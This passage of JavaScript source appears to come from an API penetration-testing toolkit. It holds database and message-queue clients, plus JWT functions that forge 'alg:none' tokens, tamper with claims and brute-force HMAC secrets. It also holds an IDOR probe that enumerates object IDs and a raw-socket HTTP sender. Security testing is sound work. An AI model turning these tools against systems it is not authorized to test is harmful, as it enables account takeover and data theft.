  const { pattern = '*', count = 100 } = args;
  let client;
  try {
    client = await redisConnect(args);
    const keys = [];
    let cursor = 0;
    do {
      const res = await client.scan(cursor, { MATCH: pattern, COUNT: count });
      // node-redis returns {cursor,keys} (v4) or [cursor,keys] (older) — handle both
      if (Array.isArray(res)) { cursor = Number(res[0]); keys.push(...res[1]); }
      else { cursor = Number(res.cursor); keys.push(...res.keys); }
    } while (cursor !== 0);
    return { keys, count: keys.length };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (client) { try { await client.quit(); } catch {} }
  }
}

async function redisGet(args) {
  const { key } = args;
  let client;
  try {
    client = await redisConnect(args);
    const value = await client.get(key);
    return { key, value };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (client) { try { await client.quit(); } catch {} }
  }
}

// MySQL / MariaDB
async function queryMySQL(args) {
  const { host = '127.0.0.1', port = 3306, database, username, password, query, timeout = 10000 } = args;
  let conn;
  try {
    const mysql = await import('mysql2/promise');
    conn = await mysql.createConnection({
      host, port, database, user: username, password: password != null ? String(password) : undefined, connectTimeout: timeout, multipleStatements: false
    });
    const [rows, fields] = await conn.query(query);
    return {
      rows,
      rowCount: Array.isArray(rows) ? rows.length : (rows && rows.affectedRows !== undefined ? rows.affectedRows : 0),
      fields: Array.isArray(fields) ? fields.map(f => ({ name: f.name, type: f.type })) : []
    };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (conn) { try { await conn.end(); } catch {} }
  }
}

async function listMySQLTables(args) {
  const { host = '127.0.0.1', port = 3306, database, username, password } = args;
  // database is interpolated into SQL — reject anything that isn't a plain identifier
  if (!/^[A-Za-z0-9_$]+$/.test(database)) {
    return { error: `Invalid database name: ${database}` };
  }
  return await queryMySQL({
    host, port, database, username, password,
    query: `SELECT table_name, table_type FROM information_schema.tables WHERE table_schema = '${database}' ORDER BY table_name`
  });
}

// SQL Server (MSSQL)
async function queryMSSQL(args) {
  const { host = '127.0.0.1', port = 1433, database, username, password, query,
          encrypt = true, trustServerCertificate = true, timeout = 15000 } = args;
  let pool;
  try {
    const mssql = (await import('mssql')).default;
    pool = new mssql.ConnectionPool({
      server: host, port, database, user: username, password: password != null ? String(password) : undefined,
      connectionTimeout: timeout, requestTimeout: timeout,
      options: { encrypt, trustServerCertificate }
    });
    await pool.connect();
    const result = await pool.request().query(query);
    const affected = Array.isArray(result.rowsAffected) ? result.rowsAffected.reduce((a, b) => a + b, 0) : 0;
    return {
      rows: result.recordset || [],
      rowCount: result.recordset ? result.recordset.length : affected,
      rowsAffected: affected
    };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (pool) { try { await pool.close(); } catch {} }
  }
}

async function listMSSQLTables(args) {
  const { host = '127.0.0.1', port = 1433, database, username, password, encrypt = true, trustServerCertificate = true } = args;
  return await queryMSSQL({
    host, port, database, username, password, encrypt, trustServerCertificate,
    query: `SELECT TABLE_SCHEMA, TABLE_NAME, TABLE_TYPE FROM INFORMATION_SCHEMA.TABLES ORDER BY TABLE_SCHEMA, TABLE_NAME`
  });
}

// MongoDB
function buildMongoUri(args) {
  if (args.uri) return args.uri;
  const { host = '127.0.0.1', port = 27017, username, password } = args;
  const auth = username ? `${encodeURIComponent(username)}:${encodeURIComponent(password || '')}@` : '';
  return `mongodb://${auth}${host}:${port}`;
}
// Connect with the modern driver (v6, MongoDB 4.2+); on a wire-version mismatch fall
// back to the legacy driver (v4) which supports old servers (MongoDB 3.6/4.0), common in the wild.
async function mongoConnect(uri, timeout) {
  const opts = { serverSelectionTimeoutMS: timeout };
  try {
    const { MongoClient } = await import('mongodb');
    const client = new MongoClient(uri, opts);
    await client.connect();
    return { client, driver: 'mongodb@6' };
  } catch (e) {
    if (/wire version|requires at least|maximum wire/i.test(e.message || '')) {
      const { MongoClient } = await import('mongodb4');
      const client = new MongoClient(uri, opts);
      await client.connect();
      return { client, driver: 'mongodb@4 (legacy server)' };
    }
    throw e;
  }
}

async function mongoFind(args) {
  const { database, collection, filter = {}, limit = 50, timeout = 10000 } = args;
  let client;
  try {
    const conn = await mongoConnect(buildMongoUri(args), timeout);
    client = conn.client;
    const docs = await client.db(database).collection(collection).find(filter).limit(limit).toArray();
    return { count: docs.length, documents: docs, driver: conn.driver };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (client) { try { await client.close(); } catch {} }
  }
}

async function listMongoCollections(args) {
  const { database, timeout = 10000 } = args;
  let client;
  try {
    const conn = await mongoConnect(buildMongoUri(args), timeout);
    client = conn.client;
    const cols = await client.db(database).listCollections().toArray();
    return { collections: cols.map(c => c.name), driver: conn.driver };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (client) { try { await client.close(); } catch {} }
  }
}

// SQLite (Node built-in node:sqlite)
async function querySQLite(args) {
  const { file, query, params = [], readonly = false } = args;
  let db;
  try {
    const { DatabaseSync } = await import('node:sqlite');
    db = new DatabaseSync(file, { readOnly: readonly });
    const stmt = db.prepare(query);
    if (/^\s*(select|pragma|with)\b/i.test(query)) {
      const rows = stmt.all(...params);
      return { rows, rowCount: rows.length };
    }
    const info = stmt.run(...params);
    return { changes: info.changes, lastInsertRowid: Number(info.lastInsertRowid) };
  } catch (error) {
    return { error: error.message };
  } finally {
    if (db) { try { db.close(); } catch {} }
  }
}

async function listSQLiteTables(args) {
  return await querySQLite({
    file: args.file,
    query: "SELECT name, type FROM sqlite_master WHERE type IN ('table','view') ORDER BY name",
    readonly: true
  });
}

// ============================================================================
// JWT TOOLKIT (pure Node crypto, no external deps)
// ============================================================================
function b64urlEncode(input) {
  return Buffer.from(input).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
}
function b64urlDecode(str) {
  let s = String(str).replace(/-/g, '+').replace(/_/g, '/');
  while (s.length % 4) s += '=';
  return Buffer.from(s, 'base64');
}
const HS_MAP = { HS256: 'sha256', HS384: 'sha384', HS512: 'sha512' };
const ASYM_MAP = { RS256: 'RSA-SHA256', RS384: 'RSA-SHA384', RS512: 'RSA-SHA512', PS256: 'sha256', PS384: 'sha384', PS512: 'sha512' };

async function jwtDecode(args) {
  const { token } = args;
  try {
    const parts = String(token).split('.');
    if (parts.length < 2) return { error: 'Not a JWT (need at least 2 segments)' };
    const header = JSON.parse(b64urlDecode(parts[0]).toString('utf8'));
    const payload = JSON.parse(b64urlDecode(parts[1]).toString('utf8'));
    const now = Math.floor(Date.now() / 1000);
    const info = {};
    if (typeof payload.exp === 'number') { info.expired = payload.exp < now; info.expiresInSeconds = payload.exp - now; }
    if (typeof payload.iat === 'number') info.issuedAt = new Date(payload.iat * 1000).toISOString();
    return { header, payload, algorithm: header.alg, signaturePresent: parts.length === 3 && parts[2].length > 0, info };
  } catch (e) { return { error: e.message }; }
}

async function jwtSign(args) {
  const { header = {}, payload = {}, secret, privateKey } = args;
  // Honor a top-level `algorithm`, else fall back to header.alg, else HS256.
  const algorithm = args.algorithm || header.alg || 'HS256';
  try {
    const crypto = await import('node:crypto');
    const alg = String(algorithm).toUpperCase();
    if (alg === 'NONE') {
      const h = { ...header, alg: 'none', typ: header.typ || 'JWT' };
      return { token: b64urlEncode(JSON.stringify(h)) + '.' + b64urlEncode(JSON.stringify(payload)) + '.', algorithm: 'none' };
    }
    const h = { typ: 'JWT', ...header, alg };
    const signingInput = b64urlEncode(JSON.stringify(h)) + '.' + b64urlEncode(JSON.stringify(payload));
    let sig;
    if (HS_MAP[alg]) {
      sig = crypto.createHmac(HS_MAP[alg], secret || '').update(signingInput).digest();
    } else if (ASYM_MAP[alg]) {
      if (!privateKey) return { error: `${alg} requires privateKey (PEM)` };
      const signer = crypto.createSign(ASYM_MAP[alg]);
      signer.update(signingInput);
      const keyOpt = alg.startsWith('PS')
        ? { key: privateKey, padding: crypto.constants.RSA_PKCS1_PSS_PADDING, saltLength: crypto.constants.RSA_PSS_SALTLEN_DIGEST }
        : privateKey;
      sig = signer.sign(keyOpt);
    } else {
      return { error: `Unsupported algorithm ${alg} (supported: HS256/384/512, RS/PS256/384/512, none)` };
    }
    return { token: signingInput + '.' + b64urlEncode(sig), algorithm: alg };
  } catch (e) { return { error: e.message }; }
}

async function jwtTamper(args) {
  const { token, setClaims = {}, setHeader = {}, alg, kid, secret } = args;
  try {
    const parts = String(token).split('.');
    if (parts.length < 2) return { error: 'Not a JWT' };
    const header = JSON.parse(b64urlDecode(parts[0]).toString('utf8'));
    const payload = JSON.parse(b64urlDecode(parts[1]).toString('utf8'));
    Object.assign(payload, setClaims);
    Object.assign(header, setHeader);
    if (kid !== undefined) header.kid = kid;
    const targetAlg = alg || header.alg || 'HS256';
    header.alg = String(targetAlg).toLowerCase() === 'none' ? 'none' : targetAlg;
    const signed = await jwtSign({ header, payload, algorithm: targetAlg, secret });
    return { ...signed, header, payload, note: String(targetAlg).toLowerCase() === 'none' ? 'alg:none attack token (no signature)' : undefined };
  } catch (e) { return { error: e.message }; }
}

async function jwtBrute(args) {
  const { token, wordlist = [], wordlistFile, algorithms } = args;
  try {
    const crypto = await import('node:crypto');
    const parts = String(token).split('.');
    if (parts.length !== 3) return { error: 'Need a signed JWT (3 segments)' };
    const header = JSON.parse(b64urlDecode(parts[0]).toString('utf8'));
    const signingInput = parts[0] + '.' + parts[1];
    const givenSig = parts[2];
    const candidates = Array.isArray(wordlist) ? wordlist.slice() : [];
    if (wordlistFile) {
      const fs = await import('node:fs');
      candidates.push(...fs.readFileSync(wordlistFile, 'utf8').split(/\r?\n/).filter(Boolean));
    }
    if (!candidates.length) return { error: 'Provide wordlist[] or wordlistFile' };
    const algs = (algorithms && algorithms.length) ? algorithms : [HS_MAP[header.alg] ? header.alg : 'HS256'];
    for (const cand of candidates) {
      for (const a of algs) {
        const hn = HS_MAP[a];
        if (!hn) continue;
        const sig = b64urlEncode(crypto.createHmac(hn, cand).update(signingInput).digest());
        if (sig === givenSig) return { found: true, secret: cand, algorithm: a };
      }
    }
    return { found: false, tried: candidates.length };
  } catch (e) { return { error: e.message }; }
}

// ============================================================================
// AUTHORIZATION TESTING (IDOR / BOLA / BFLA) — reuses sendHttpRequest
// ============================================================================
async function respFingerprint(resp) {
  const crypto = await import('node:crypto');
  if (resp && resp.error) return { error: resp.error };
  const bodyStr = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data ?? '');
  return {
    status: resp.status,
    length: bodyStr.length,
    sha256: crypto.createHash('sha256').update(bodyStr).digest('hex').slice(0, 16),
    contentType: resp.headers && (resp.headers['content-type'] || resp.headers['Content-Type'])
  };
}

function mergeAuthorizationHeaders(base, overrides = {}) {
  const out = { ...base };
  for (const [name, value] of Object.entries(overrides)) {
    for (const existing of Object.keys(out)) if (existing.toLowerCase() === name.toLowerCase()) delete out[existing];
    if (value !== null && value !== undefined) out[name] = value;
  }
  return out;
}

function authorizationHeaderMap(value) {
  return value !== null && typeof value === 'object' && !Array.isArray(value)
    && Object.values(value).every(item => item === null || typeof item === 'string' || typeof item === 'number');
}

async function authMatrixTest(args) {
  const { method = 'GET', url, headers = {}, body, contentType, identities = [], execution,
          credentialHeaders = [], followRedirects = false, allowInsecure = false, proxy } = args;
  if (!Array.isArray(identities) || !identities.length || identities.length > 100
      || identities.some(idn => !idn || typeof idn !== 'object' || Array.isArray(idn)))
    return { error: 'Provide 1..100 explicit identities', network_requests_sent: 0 };
  if (!authorizationHeaderMap(headers) || identities.some(idn =>
      (idn.headers !== undefined && !authorizationHeaderMap(idn.headers))
      || ['token', 'tokenHeader', 'tokenPrefix'].some(key => idn[key] !== undefined && typeof idn[key] !== 'string')))
    return { error: 'Identity headers and token fields must be valid before any comparison', network_requests_sent: 0 };
  if (!Array.isArray(credentialHeaders) || credentialHeaders.some(name => typeof name !== 'string' || !name))
    return { error: 'credentialHeaders must contain header names', network_requests_sent: 0 };
  const review = reviewProbeExecution({ method, url, execution });
  if (review.deferReason) return { status: 'deferred', reason: review.deferReason, results: [], requestAttempts: 0, network_requests_sent: 0 };
  const credentialNames = new Set(['authorization', 'proxy-authorization', 'cookie', 'x-api-key', 'x-auth-token', 'x-access-token', 'token',
    ...credentialHeaders.map(name => name.toLowerCase()), ...identities.map(idn => String(idn.tokenHeader || 'Authorization').toLowerCase())]);
  const shared = Object.fromEntries(Object.entries(headers).filter(([name]) => !credentialNames.has(name.toLowerCase())));
  const removedSharedHeaderNames = Object.keys(headers).filter(name => credentialNames.has(name.toLowerCase()));
  const effectiveRedirects = followRedirects && review.execution.effect !== 'controlled-write' && !Number.isFinite(review.requestBudget);
  const results = [];
  for (const idn of identities) {
    if (results.length >= review.requestBudget) break;
    let h = mergeAuthorizationHeaders(shared, idn.headers);
    if (idn.token) {
      const hdr = idn.tokenHeader || 'Authorization';
      const prefix = idn.tokenPrefix !== undefined ? idn.tokenPrefix : 'Bearer ';
      h = mergeAuthorizationHeaders(h, { [hdr]: prefix + idn.token });
    }
    const resp = await sendHttpRequest({ method, url, headers: h, body, contentType, followRedirects: effectiveRedirects, allowInsecure, proxy });
    results.push({ identity: idn.name || 'unnamed', identityAuthentication: 'unverified', ...(await respFingerprint(resp)), ...businessResponseSignals(resp), response: resp });
  }
  const groups = {};
  for (const r of results) if (r.sha256) (groups[r.sha256] ||= []).push(r.identity);
  const identicalResponses = Object.values(groups).filter(g => g.length > 1);
  const identitiesWithTransport2xx = results.filter(r => r.transport2xx).map(r => r.identity);
  return {
    results, identicalResponses, identitiesWithTransport2xx,
    status: results.length < identities.length ? 'partial-budget' : 'completed-comparisons',
    requestAttempts: results.length, identitiesPlanned: identities.length,
    removedSharedHeaderNames, followRedirects: effectiveRedirects,
    identitiesWithBusinessDenialSignals: results.filter(r => r.businessDenialSignals.length).map(r => r.identity),
    identitiesWithUnknownAccess: results.filter(r => r.transport2xx && !r.businessDenialSignals.length).map(r => r.identity),
    note: 'Identity headers are isolated, but credentials in URL/body, proxies or other custom headers require caller review; labels do not verify the active identity. HTTP 2xx and identical hashes are observations only. Check identity, ownership, sharing/public policy and actual effects. A completed comparison is not a vulnerability verdict; partial budgets never cover unsent identities.'
  };
}

async function idorProbe(args) {
  const { method = 'GET', urlTemplate, bodyTemplate, placeholder = 'FUZZ', values, range,
          headers = {}, contentType, token, tokenHeader = 'Authorization', tokenPrefix = 'Bearer ',
          execution, maxValues = 100, followRedirects = false, allowInsecure = false, proxy } = args;
  const invalid = error => ({ error, network_requests_sent: 0 });
  if (!authorizationHeaderMap(headers) || (token !== undefined && typeof token !== 'string')) return invalid('Invalid headers or token');
  if (!Number.isSafeInteger(maxValues) || maxValues < 1 || maxValues > 1000) return invalid('maxValues must be an integer from 1 to 1000');
  if (typeof placeholder !== 'string' || !placeholder || placeholder.length > 256) return invalid('placeholder must be nonempty');
  if (typeof urlTemplate !== 'string' || (!urlTemplate.includes(placeholder) && !String(bodyTemplate ?? '').includes(placeholder)))
    return invalid('placeholder must occur in urlTemplate or bodyTemplate');
  if (values !== undefined && !Array.isArray(values)) return invalid('values must be an array');
  let vals = Array.isArray(values) ? values.slice() : [];
  if (range !== undefined) {
    if (!range || !Number.isSafeInteger(range.start) || !Number.isSafeInteger(range.end)) return invalid('range endpoints must be safe integers');
    const step = range.step ?? (range.start <= range.end ? 1 : -1);
    if (!Number.isSafeInteger(step) || step === 0 || (range.end - range.start) * step < 0) return invalid('range step must progress toward end');
    const first = BigInt(range.start), stride = BigInt(step);
    const count = (BigInt(range.end) - first) / stride + 1n;
    if (count > BigInt(maxValues - vals.length)) return invalid('identifier count exceeds maxValues');
    for (let index = 0n; index < count; index++) vals.push(Number(first + index * stride));
  }
  if (!vals.length || vals.length > maxValues) return invalid('Provide a bounded values[] or range within maxValues');
  if (vals.some(v => (typeof v !== 'string' && typeof v !== 'number') || (typeof v === 'number' && !Number.isFinite(v))
      || (typeof v === 'string' && (v.length > 2048 || /[\x00-\x1f\x7f]/.test(v))))) return invalid('identifiers must be raw strings or finite numbers');
  let origin, requests;
  try {
    origin = new URL(urlTemplate).origin;
    requests = vals.map(v => {
      const url = String(urlTemplate).split(placeholder).join(encodeURIComponent(String(v)));
      if (new URL(url).origin !== origin) throw new Error('origin changed');
      const body = bodyTemplate ? String(bodyTemplate).split(placeholder).join(String(v)) : undefined;
      if (body && String(contentType || headers['Content-Type'] || headers['content-type'] || '').toLowerCase().includes('application/json')) JSON.parse(body);
      return { url, body };
    });
  } catch { return invalid('invalid template, identifier changes origin, or body is not valid JSON'); }
  const reviews = requests.map(req => reviewProbeExecution({ method, url: req.url, execution }));
  const deferred = reviews.find(review => review.deferReason);
  if (deferred) return { status: 'deferred', reason: deferred.deferReason, results: [], requestAttempts: 0, network_requests_sent: 0 };
  const requestBudget = reviews[0].requestBudget;
  const effectiveRedirects = followRedirects && reviews[0].execution.effect !== 'controlled-write' && !Number.isFinite(requestBudget);
  const h = token ? mergeAuthorizationHeaders(headers, { [tokenHeader]: tokenPrefix + token }) : { ...headers };
  const results = [];
  for (let index = 0; index < vals.length && index < requestBudget; index++) {
    const v = vals[index], { url: u, body: b } = requests[index];
    const resp = await sendHttpRequest({ method, url: u, headers: h, body: b, contentType, followRedirects: effectiveRedirects, allowInsecure, proxy });
    results.push({ value: v, url: u, ...(await respFingerprint(resp)), ...businessResponseSignals(resp), response: resp });
  }
  const ok = results.filter(r => r.status >= 200 && r.status < 300);
  const distinctBodies = [...new Set(ok.map(r => r.sha256))];
  return {
    total: results.length, results, valuesPlanned: vals.length, requestAttempts: results.length,
    status: results.length < vals.length ? 'partial-budget' : 'completed-comparisons', followRedirects: effectiveRedirects,
    transport2xxValues: ok.map(r => r.value),
    distinctTransport2xxBodyCount: distinctBodies.length,
    businessDeniedValues: results.filter(r => r.businessDenialSignals.length).map(r => r.value),
    accessUnknownValues: ok.filter(r => !r.businessDenialSignals.length).map(r => r.value),
    note: 'HTTP 2xx, distinct hashes and reflected identifiers do not prove object access or IDOR. Explicit business refusals are separate signals; other business access remains unknown. Check controlled identities, object ownership, sharing/public policy and actual data/action against normal requests. Returned response evidence is retained; no authorization verdict is produced.'
  };
}

// ============================================================================
// RAW HTTP (Burp Repeater style)
// ============================================================================
function parseRawHttp(raw) {
  const norm = raw.includes('\r\n') ? raw : raw.replace(/\n/g, '\r\n');
  const idx = norm.indexOf('\r\n\r\n');
  const head = idx >= 0 ? norm.slice(0, idx) : norm;
  const body = idx >= 0 ? norm.slice(idx + 4) : '';
  const lines = head.split('\r\n');
  const requestLine = lines.shift() || '';
  const [method, path] = requestLine.split(/\s+/);
  const headers = {};
  for (const l of lines) {
    const p = l.indexOf(':');
    if (p > 0) headers[l.slice(0, p).trim()] = l.slice(p + 1).trim();
  }
  return { method, path, headers, body };
}

async function httpRaw(args) {
  const {
    raw, host, port, tls = false, servername, normalizeNewlines = true,
    method, url, headers = {}, body, contentType,
    followRedirects = false, maxRedirects = 0, allowInsecure = true, proxy, timeout = 15000, maxBytes = 524288
  } = args;

  // Socket mode: raw + host -> byte-level send, raw response back
  if (raw && host) {
    const net = await import('node:net');
    const tlsMod = await import('node:tls');
    const p = port || (tls ? 443 : 80);
    let payload = (normalizeNewlines && !raw.includes('\r\n')) ? raw.replace(/\n/g, '\r\n') : raw;
    if (!payload.includes('\r\n\r\n')) payload += '\r\n\r\n';
    return await new Promise((resolve) => {
      let out = Buffer.alloc(0);
      let done = false;
      const finish = (err) => {
        if (done) return; done = true;
        try { socket.destroy(); } catch {}
        if (err && out.length === 0) return resolve({ error: err.message || String(err) });
        const text = out.toString('utf8');
        const hi = text.indexOf('\r\n\r\n');
        const statusLine = (hi >= 0 ? text.slice(0, hi) : text).split('\r\n')[0] || '';
        const m = statusLine.match(/HTTP\/[\d.]+\s+(\d{3})/);
        resolve({ mode: 'socket', status: m ? Number(m[1]) : null, statusLine, bytes: out.length, rawResponse: text });
      };
      const onConnect = () => { try { socket.write(payload); } catch (e) { finish(e); } };
      const socket = tls
        ? tlsMod.connect({ host, port: p, servername: servername || host, rejectUnauthorized: !allowInsecure }, onConnect)
        : net.connect({ host, port: p }, onConnect);
      socket.on('data', d => { out = Buffer.concat([out, d]); if (out.length > 2 * 1024 * 1024) finish(); });
      socket.on('error', finish);
      socket.on('end', () => finish());
      socket.on('close', () => finish());
      socket.setTimeout(timeout, () => finish(new Error('socket timeout')));
    });
  }

  // Structured mode: parse raw (no host) or use fields -> axios via sendHttpRequest
  let m = method, u = url, h = { ...headers }, b = body;
  if (raw && !host) {
    const parsed = parseRawHttp(raw);
    m = m || parsed.method;
    b = b !== undefined ? b : parsed.body;
    h = { ...parsed.headers, ...h };
    if (!u) {
      const hostHdr = parsed.headers.Host || parsed.headers.host;
      if (hostHdr) u = (tls ? 'https://' : 'http://') + hostHdr + (parsed.path || '');
    }
  }
  if (!u) return { error: 'Provide url (structured) or raw+host (socket mode) or raw containing a Host header' };
  return await sendHttpRequest({ method: m || 'GET', url: u, headers: h, body: b, contentType, followRedirects, maxRedirects, allowInsecure, proxy, timeout, maxBytes });
}

// ============================================================================
// ELASTICSEARCH / OPENSEARCH (HTTP/JSON)
// ============================================================================
async function esHttp({ baseUrl, method = 'GET', path, body, username, password, apiKey, insecure = true, timeout = 15000 }) {
  if (!baseUrl) return { error: 'baseUrl is required, e.g. http://host:9200' };
  try {
    const axios = await import('axios');
    const headers = { 'Content-Type': 'application/json' };
    if (apiKey) headers['Authorization'] = `ApiKey ${apiKey}`;
    const resp = await axios.default({
      method,
      url: baseUrl.replace(/\/$/, '') + path,
      headers,
      auth: (username || password) ? { username, password } : undefined,
      data: body,
      timeout,
      validateStatus: () => true,
      httpsAgent: insecure ? new (await import('https')).Agent({ rejectUnauthorized: false }) : undefined
    });
    return { status: resp.status, data: resp.data };
  } catch (e) { return { error: e.message }; }
}
async function esSearch(args) {
  const { baseUrl, index = '_all', query, size = 10, username, password, apiKey, insecure, timeout } = args;
  return await esHttp({ baseUrl, method: 'POST', path: `/${index}/_search`, body: { size, query: query || { match_all: {} } }, username, password, apiKey, insecure, timeout });
}
async function esIndices(args) {
  const { baseUrl, username, password, apiKey, insecure, timeout } = args;
  return await esHttp({ baseUrl, method: 'GET', path: '/_cat/indices?format=json&v=true', username, password, apiKey, insecure, timeout });
}
async function esRequest(args) {
  const { baseUrl, method = 'GET', path, body, username, password, apiKey, insecure, timeout } = args;
  if (!path) return { error: 'path is required, e.g. /_cluster/health' };
  return await esHttp({ baseUrl, method, path: path.startsWith('/') ? path : '/' + path, body, username, password, apiKey, insecure, timeout });
}

// ============================================================================
// gRPC (server reflection, grpcurl-style)
// ============================================================================
async function grpcReflectionClient(address, plaintext) {
  const gm = await import('@grpc/grpc-js');
  const grpc = gm.credentials ? gm : gm.default;
  const rm = await import('grpc-reflection-js');
  const Client = rm.Client || (rm.default && rm.default.Client);
  const creds = plaintext ? grpc.credentials.createInsecure() : grpc.credentials.createSsl();
  return { grpc, client: new Client(address, creds), creds };
}
async function grpcList(args) {
  const { address, plaintext = true } = args;
  try {
    const { client } = await grpcReflectionClient(address, plaintext);
    const services = await client.listServices();
    const out = {};
    for (const svc of services) {
      if (svc.startsWith('grpc.reflection') || svc.startsWith('grpc.health')) { out[svc] = '(reflection/health service)'; continue; }
      try {
        const root = await client.fileContainingSymbol(svc);
        const service = root.lookupService(svc);
        out[svc] = Object.keys(service.methods).map(mn => {
          const m = service.methods[mn];
          return { method: mn, requestType: m.requestType, responseType: m.responseType, clientStreaming: !!m.requestStream, serverStreaming: !!m.responseStream };
        });
      } catch (e) { out[svc] = { error: e.message }; }
    }
    return { address, services: out };
  } catch (e) { return { error: e.message }; }
}
async function grpcCall(args) {
  const { address, service, method, data = {}, metadata = {}, plaintext = true, timeout = 15000 } = args;
  try {
    const { grpc, client, creds } = await grpcReflectionClient(address, plaintext);
    const root = await client.fileContainingSymbol(service);
    const svc = root.lookupService(service);
    const m = svc.methods[method];
    if (!m) return { error: `Method ${method} not found on ${service}` };
    if (m.requestStream || m.responseStream) return { error: 'Only unary methods are supported' };
    m.resolve();
    const reqType = m.resolvedRequestType || root.lookupType(m.requestType);
    const resType = m.resolvedResponseType || root.lookupType(m.responseType);
    const generic = new grpc.Client(address, creds);
    const serialize = (arg) => Buffer.from(reqType.encode(reqType.create(arg)).finish());
    const deserialize = (buf) => resType.toObject(resType.decode(buf), { defaults: true, longs: String, enums: String, bytes: String });
    const md = new grpc.Metadata();
    for (const [k, v] of Object.entries(metadata)) md.set(k, String(v));
    const deadline = new Date(Date.now() + timeout);
    return await new Promise((resolve) => {
      generic.makeUnaryRequest(`/${service}/${method}`, serialize, deserialize, data, md, { deadline }, (err, res) => {
        try { generic.close(); } catch {}
        if (err) return resolve({ error: `${err.code || ''} ${err.details || err.message}`.trim() });
        resolve({ response: res });
      });
    });
  } catch (e) { return { error: e.message }; }
}

// ============================================================================
// MESSAGE QUEUES (Kafka / RabbitMQ / MQTT)
// ============================================================================
async function kafkaClient(args) {
  const mod = await import('kafkajs');
  const Kafka = mod.Kafka || (mod.default && mod.default.Kafka);
  const cfg = { clientId: 'api-testing-plus', brokers: args.brokers, ssl: args.ssl || false, connectionTimeout: args.timeout || 10000, retry: { retries: 1 } };
  if (args.sasl) cfg.sasl = args.sasl;
  return new Kafka(cfg);
}
async function kafkaListTopics(args) {
  let admin;
  try {
    admin = (await kafkaClient(args)).admin();
    await admin.connect();
    return { topics: await admin.listTopics() };
  } catch (e) { return { error: e.message }; }
  finally { if (admin) { try { await admin.disconnect(); } catch {} } }
}
async function kafkaProduce(args) {
  const { topic, messages } = args;
  let producer;
  try {
    producer = (await kafkaClient(args)).producer();
    await producer.connect();
    const result = await producer.send({ topic, messages: messages.map(m => ({ key: m.key, value: String(m.value) })) });
    return { sent: messages.length, result };
  } catch (e) { return { error: e.message }; }
  finally { if (producer) { try { await producer.disconnect(); } catch {} } }
}
async function kafkaConsume(args) {
  const { topic, groupId, maxMessages = 10, fromBeginning = true, timeout = 8000 } = args;
  let consumer;
  const collected = [];
  try {
    consumer = (await kafkaClient(args)).consumer({ groupId: groupId || `apt-${process.pid}-${Date.now()}` });
    await consumer.connect();
    await consumer.subscribe({ topic, fromBeginning });
    await new Promise((resolve) => {
      const timer = setTimeout(resolve, timeout);
      consumer.run({
        eachMessage: async ({ partition, message }) => {
          collected.push({ partition, offset: message.offset, key: message.key ? message.key.toString() : null, value: message.value ? message.value.toString() : null });
          if (collected.length >= maxMessages) { clearTimeout(timer); resolve(); }
        }
      }).catch(() => {});
    });
    return { count: collected.length, messages: collected };
  } catch (e) { return { error: e.message, count: collected.length, messages: collected }; }
  finally { if (consumer) { try { await consumer.disconnect(); } catch {} } }
}
async function amqpConnect(url) {
  const mod = await import('amqplib');
  const connect = mod.connect || (mod.default && mod.default.connect);
  return await connect(url);
}
async function amqpPublish(args) {
  const { url, exchange = '', routingKey, message } = args;
  let conn;
  try {
    conn = await amqpConnect(url);
    const ch = await conn.createChannel();
    const published = ch.publish(exchange, routingKey, Buffer.from(String(message)));
    await ch.close();
    return { published, exchange, routingKey };
  } catch (e) { return { error: e.message }; }
  finally { if (conn) { try { await conn.close(); } catch {} } }
}
async function amqpGet(args) {
  const { url, queue, ack = false } = args;
  let conn;
  try {
    conn = await amqpConnect(url);
    const ch = await conn.createChannel();
    const msg = await ch.get(queue, { noAck: false });
    if (!msg) { await ch.close(); return { empty: true }; }
    const content = msg.content.toString();
    if (ack) ch.ack(msg); else ch.nack(msg, false, true);
    await ch.close();
    return { content, fields: msg.fields, properties: msg.properties, acked: ack };
  } catch (e) { return { error: e.message }; }
  finally { if (conn) { try { await conn.close(); } catch {} } }
}
async function mqttModule() {
  const mod = await import('mqtt');
  return mod.default || mod;
}
async function mqttPublish(args) {
  const { url, topic, message, qos = 0, username, password, timeout = 8000 } = args;
  const mqtt = await mqttModule();
  return await new Promise((resolve) => {
    let done = false;
    const client = mqtt.connect(url, { username, password, connectTimeout: timeout, reconnectPeriod: 0 });
    const fin = (r) => { if (done) return; done = true; try { client.end(true); } catch {} resolve(r); };
    const t = setTimeout(() => fin({ error: 'connect/publish timeout' }), timeout);
    client.on('connect', () => client.publish(topic, String(message), { qos }, (err) => { clearTimeout(t); fin(err ? { error: err.message } : { published: true, topic }); }));
    client.on('error', (e) => { clearTimeout(t); fin({ error: e.message }); });
  });
}
async function mqttSubscribe(args) {
  const { url, topic = '#', durationMs = 5000, maxMessages = 20, qos = 0, username, password } = args;
  const mqtt = await mqttModule();
  const messages = [];
  return await new Promise((resolve) => {
    let done = false;
    const client = mqtt.connect(url, { username, password, connectTimeout: Math.min(durationMs, 8000), reconnectPeriod: 0 });
    const fin = (extra) => { if (done) return; done = true; try { client.end(true); } catch {} resolve(extra || { count: messages.length, messages }); };
    const t = setTimeout(() => fin(), durationMs);
    client.on('connect', () => client.subscribe(topic, { qos }, (err) => { if (err) { clearTimeout(t); fin({ error: err.message }); } }));
    client.on('message', (tp, payload) => { messages.push({ topic: tp, message: payload.toString() }); if (messages.length >= maxMessages) { clearTimeout(t); fin(); } });
    client.on('error', (e) => { clearTimeout(t); fin({ error: e.message }); });
  });
}

// ============================================================================
// UTILITIES (codec / secret extraction / response diff)
// ============================================================================
async function codec(args) {
  const { action = 'encode', type = 'base64', input = '' } = args;
  try {
    const s = String(input);
    if (action === 'hash') {
      const crypto = await import('node:crypto');
      const algo = ['md5', 'sha1', 'sha256', 'sha512'].includes(type) ? type : 'sha256';
      return { action, type: algo, output: crypto.createHash(algo).update(s).digest('hex') };
    }
    if (action === 'encode') {
      switch (type) {
        case 'base64': return { output: Buffer.from(s).toString('base64') };
        case 'base64url': return { output: Buffer.from(s).toString('base64url') };
        case 'url': return { output: encodeURIComponent(s) };
        case 'hex': return { output: Buffer.from(s).toString('hex') };
        default: return { error: `Unknown encode type: ${type}` };
      }
    }
    if (action === 'decode') {
      switch (type) {
